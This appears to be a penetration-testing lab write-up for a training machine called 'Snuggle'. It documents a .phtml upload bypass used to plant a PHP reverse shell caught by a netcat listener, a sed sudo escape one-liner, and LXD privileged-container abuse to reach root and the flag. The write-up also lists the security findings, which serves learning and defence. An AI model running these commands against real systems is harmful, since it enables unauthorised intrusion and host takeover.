# SNUGGLE – Cybersecurity Lab

## 📌 Overview

Snuggle is a hands-on Linux penetration testing lab focused on network enumeration, web application analysis, HTTP Basic Authentication testing, unrestricted file upload vulnerabilities, PHP reverse shell exploitation, Linux privilege enumeration, sudo permission misconfiguration, and privilege escalation through LXD container abuse.

The objective was to identify exposed services, discover hidden web directories, access the application's administration area using weak HTTP Basic Authentication credentials, bypass file upload restrictions using the `.phtml` extension, obtain a reverse shell as the low-privileged `www-data` user, exploit a misconfigured sudo permission to gain access as `john`, identify LXD group membership, investigate privileged container configurations, access the host filesystem through an LXD container, and obtain root access.

## 🎯 Objectives

- Identify open ports and running services.
- Perform network enumeration using Nmap.
- Enumerate web directories using DIRB.
- Identify HTTP Basic Authentication.
- Discover weak authentication credentials.
- Access the web application's administration area.
- Investigate file upload functionality.
- Identify file extension restrictions.
- Bypass PHP upload restrictions using the `.phtml` extension.
- Upload a PHP reverse shell.
- Establish a reverse shell connection.
- Obtain initial access as the `www-data` user.
- Upgrade the reverse shell to an interactive TTY.
- Enumerate sudo permissions.
- Identify the misconfigured sudo permission for Sed.
- Exploit Sed to obtain access as the `john` user.
- Enumerate Linux group memberships.
- Identify LXD group membership.
- Enumerate existing LXD containers.
- Investigate privileged container configurations.
- Identify the host root filesystem mounted inside a container.
- Obtain root access through LXD container execution.
- Retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Snuggle |
| Hostname | Snuggle |
| Target IP | 10.0.0.169 |
| Operating System | Linux |
| Kernel Version | 4.15.0-194-generic |
| Domain | N/A |
| Initial Credentials | john |
| ICMP Response | Yes |
| Firewall | Yes |
| SSH Port | 22 |
| HTTP Port | 80 |
| Web Server | Apache 2.4.29 |
| Web Application | HTTP Basic Authentication Protected Admin Area |
| Initial Access | PHP Reverse Shell |
| Initial User | www-data |
| Authentication Credentials | admin:admin123 |
| Shell Upgrade | Python TTY |
| Lateral Privilege Escalation | Sudo Sed |
| Intermediate User | john |
| Group Membership | lxd |
| Container Name | ignite |
| Additional Container | rested-lioness |
| Container Runtime | LXD |
| Privileged Container | Yes |
| Host Filesystem Mount | /mnt/root |
| Final Access | Root |
| Final Flag | 0d6a59b46437df70ab6c2b9b3bef717f |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- DIRB – Web directory enumeration
- Browser – Web application analysis
- HTTP Basic Authentication – Authentication testing
- PHP Reverse Shell – Remote shell access
- Netcat – Reverse shell listener
- Python – Interactive TTY upgrade
- Linux Commands – System and user enumeration
- sudo -l – Sudo permission enumeration
- Sed – Sudo misconfiguration analysis
- find – SUID binary enumeration
- groups – Linux group enumeration
- LXC – Container enumeration and management
- LXD – Linux container management
- Linux Shell – Privilege escalation and post-exploitation

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Started with an Nmap scan against the target to identify open ports and running services.

```bash
nmap 10.0.0.169 -p-
```

The scan identified two open TCP ports:

| Port | Service |
|---|---|
| 22 | SSH |
| 80 | HTTP |

Important findings:

- SSH was accessible on port 22.
- HTTP was accessible on port 80.
- The web server was selected for further enumeration.

### 2. Web Directory Enumeration – DIRB

Performed directory enumeration against the web application to identify hidden directories and files.

```bash
dirb http://10.0.0.169
```

The scan identified three important paths:

| Path | Description |
|---|---|
| /assets | Protected application directory |
| /index.html | Main webpage |
| /server-status | Apache server status endpoint |

The `/assets` directory was selected for further investigation because it required authentication.

### 3. HTTP Basic Authentication Testing

Accessed the following directory through the browser:

```text
http://10.0.0.169/assets/
```

The server displayed an HTTP Basic Authentication login prompt.

Tested the default credentials:

```text
Username: admin
Password: admin123
```

Finding:

- Authentication was successful.
- Access to the application's administration area was obtained.
- The admin area contained a file upload functionality.

The file upload feature was selected for further investigation.

### 4. Web Application File Upload Analysis

Inspected the file upload functionality available inside the administration area.

Finding:

- The application provided a file upload form.
- The `.php` extension was blocked.
- The upload functionality did not properly restrict alternative executable PHP extensions.

The `.phtml` extension was used instead to upload a PHP reverse shell.

This demonstrated an insufficient file upload validation mechanism.

### 5. File Upload Restriction Bypass – PHTML

Prepared a PHP reverse shell and changed its extension to:

```text
php-reverse-shell.phtml
```

Uploaded the file through the application's administration interface.

The uploaded files were accessible under:

```text
/assets/uploads/
```

The directory listing revealed several files, including:

```text
D3falt_shell.exe
cat.phtml
hi.phtml
php-reverse-shell.phtml
```

Finding:

- The `.phtml` file was successfully uploaded.
- The application did not adequately validate alternative PHP extensions.
- The uploaded PHP reverse shell was accessible through the web server.

### 6. Reverse Shell Listener – Netcat

Started a Netcat listener on the attacking machine to receive the reverse connection.

```bash
nc -lvnp 1234
```

Listener information:

| Parameter | Value |
|---|---|
| Tool | Netcat |
| Attacker IP | 10.0.0.63 |
| Listening Port | 1234 |

The listener was started before accessing the uploaded reverse shell.

### 7. PHP Reverse Shell Execution

Accessed the uploaded reverse shell through the browser:

```text
http://10.0.0.169/assets/uploads/php-reverse-shell.phtml
```

The PHP reverse shell executed on the target web server and initiated a connection back to the attacking machine.

Finding:

- The reverse connection was successfully established.
- A remote shell was obtained.
- The initial shell was running under the `www-data` account.

Verified the current user:

```bash
whoami
```

Output:

```text
www-data
```

This confirmed successful initial access to the target machine.

### 8. Interactive Shell Upgrade – Python TTY

The initial reverse shell was not fully interactive.

Used Python to upgrade the shell to a more interactive Bash environment.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Finding:

- Successfully upgraded the reverse shell.
- Obtained a more interactive terminal.
- Continued Linux privilege enumeration.

### 9. Linux Privilege Enumeration – Sudo

Investigated the sudo permissions available to the `www-data` user.

Executed:

```bash
sudo -l
```

Finding:

The sudo configuration allowed `www-data` to execute the Sed binary as the `john` user without requiring a password.

The important permission was:

```text
(john) NOPASSWD: /bin/sed
```

This represented a privilege escalation opportunity because Sed supports command execution functionality.

### 10. Privilege Escalation – Sed

Abused the misconfigured sudo permission to execute a shell as the `john` user.

Executed:

```bash
sudo -u john /bin/sed -n '1e exec /bin/sh 1>&0' /etc/hosts
```

Explanation:

- `sudo -u john` executes the command as the john user.
- `/bin/sed` invokes the permitted Sed binary.
- The Sed expression executes a shell command.
- `/bin/sh` starts an interactive shell.

Verified the current user:

```bash
whoami
```

Output:

```text
john
```

Finding:

- Successfully bypassed the restricted privilege boundary.
- Obtained shell access as the `john` user.
- Identified a new privilege escalation opportunity.

### 11. LXD Group Enumeration

Investigated the group memberships of the `john` user.

Executed:

```bash
groups
```

Output:

```text
john lxd
```

Finding:

The `john` account was a member of the `lxd` group.

LXD group membership can provide a privilege escalation opportunity when users have access to privileged containers or insecure container configurations.

Further investigation was performed against the existing LXD containers.

### 12. LXD Container Enumeration

Listed the available LXD containers:

```bash
lxc list
```

Finding:

Two existing containers were identified:

| Container Name | Status |
|---|---|
| ignite | RUNNING |
| rested-lioness | RUNNING |

The `ignite` container was selected for configuration analysis.

### 13. LXD Container Configuration Analysis

Inspected the configuration of the `ignite` container.

Executed:

```bash
lxc config show ignite
```

Finding:

The container configuration revealed two important security misconfigurations:

**1. Privileged Container Enabled**

```text
security.privileged: "true"
```

This indicated that the container was running in privileged mode.

**2. Host Root Filesystem Mounted**

The configuration showed that the host's root filesystem was mounted inside the container:

```text
Source: /
Path: /mnt/root
```

This meant that the container had access to the host filesystem through `/mnt/root`.

The combination of privileged container execution and the host filesystem mount created a direct path to host-level root access.

### 14. Host Filesystem Enumeration Through LXD

Used the existing `ignite` container to inspect the mounted host filesystem.

Executed:

```bash
lxc exec ignite -- ls -la /mnt/root
```

The command successfully listed the host root filesystem.

Further verified the container's identity:

```bash
lxc exec ignite -- id
```

The output confirmed root-level identity inside the container.

Identified the target hostname:

```bash
lxc exec ignite -- cat /mnt/root/etc/hostname
```

Output:

```text
Snuggle
```

Finding:

- Successfully accessed the host filesystem.
- Confirmed the container was running in privileged mode.
- Identified the host filesystem mounted at `/mnt/root`.

### 15. Root Access Through LXD

Started an interactive shell inside the existing privileged container.

Executed:

```bash
lxc exec ignite -- /bin/sh
```

Verified the current user:

```bash
whoami
```

Output:

```text
root
```

Finding:

- Successfully obtained root-level shell access.
- The privileged container configuration allowed access to the host root filesystem.
- No separate kernel exploit was required.

The LXD configuration resulted in complete compromise of the host system.

## POST-EXPLOITATION

### 16. Final Flag Discovery

After obtaining root access through the mounted host filesystem, navigated to the host root user's directory.

```bash
cd /mnt/root/root
```

Listed the available files:

```bash
ls
```

Discovered:

```text
flag.txt
```

Read the final flag:

```bash
cat flag.txt
```

**Final Flag:**

```text
0d6a59b46437df70ab6c2b9b3bef717f
```

The final flag was successfully retrieved.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap port scan.
2. Open ports and service identification.
3. DIRB directory enumeration.
4. Discovered `/assets` directory.
5. HTTP Basic Authentication prompt.
6. Successful admin authentication.
7. Web application file upload page.
8. PHP extension restriction.
9. PHTML file upload.
10. Uploaded files directory listing.
11. Netcat reverse shell listener.
12. Successful reverse shell connection.
13. Initial www-data shell.
14. Python TTY upgrade.
15. Sudo permission enumeration.
16. Sed sudo misconfiguration.
17. Successful john user access.
18. LXD group membership.
19. LXC container enumeration.
20. LXD ignite container configuration.
21. Privileged container identification.
22. Host filesystem mounted at `/mnt/root`.
23. Host filesystem enumeration.
24. Root identity verification.
25. Final flag discovery.

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Web Application Enumeration
- DIRB Directory Scanning
- HTTP Basic Authentication
- Credential Discovery
- Web Application File Upload Analysis
- File Extension Restriction Bypass
- PHTML File Upload
- PHP Reverse Shell
- Netcat Listener Configuration
- Reverse Shell Establishment
- Linux User Enumeration
- Python TTY Upgrade
- Sudo Permission Enumeration
- Sed Command Analysis
- Linux Privilege Escalation
- User Context Switching
- Linux Group Enumeration
- LXD Group Analysis
- LXC Container Enumeration
- LXD Configuration Analysis
- Privileged Container Analysis
- Host Filesystem Mount Analysis
- Container-Based Privilege Escalation
- Root Access Verification
- Post-Exploitation
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Weak HTTP Basic Authentication credentials | May allow unauthorized access to the administration area. |
| Insufficient file upload validation | Allows potentially executable PHP files to be uploaded. |
| PHP extension restriction bypass | Alternative executable extensions may bypass upload filters. |
| Unrestricted access to uploaded files | May allow uploaded scripts to be executed remotely. |
| Sudo permission misconfiguration for Sed | Allows privilege escalation from www-data to john. |
| Unrestricted LXD group membership | May provide access to privileged container management. |
| Privileged LXD container | Can increase the risk of host-level compromise. |
| Host root filesystem mounted inside container | Exposes sensitive host files and directories. |
| Insecure container configuration | Can allow complete host compromise. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
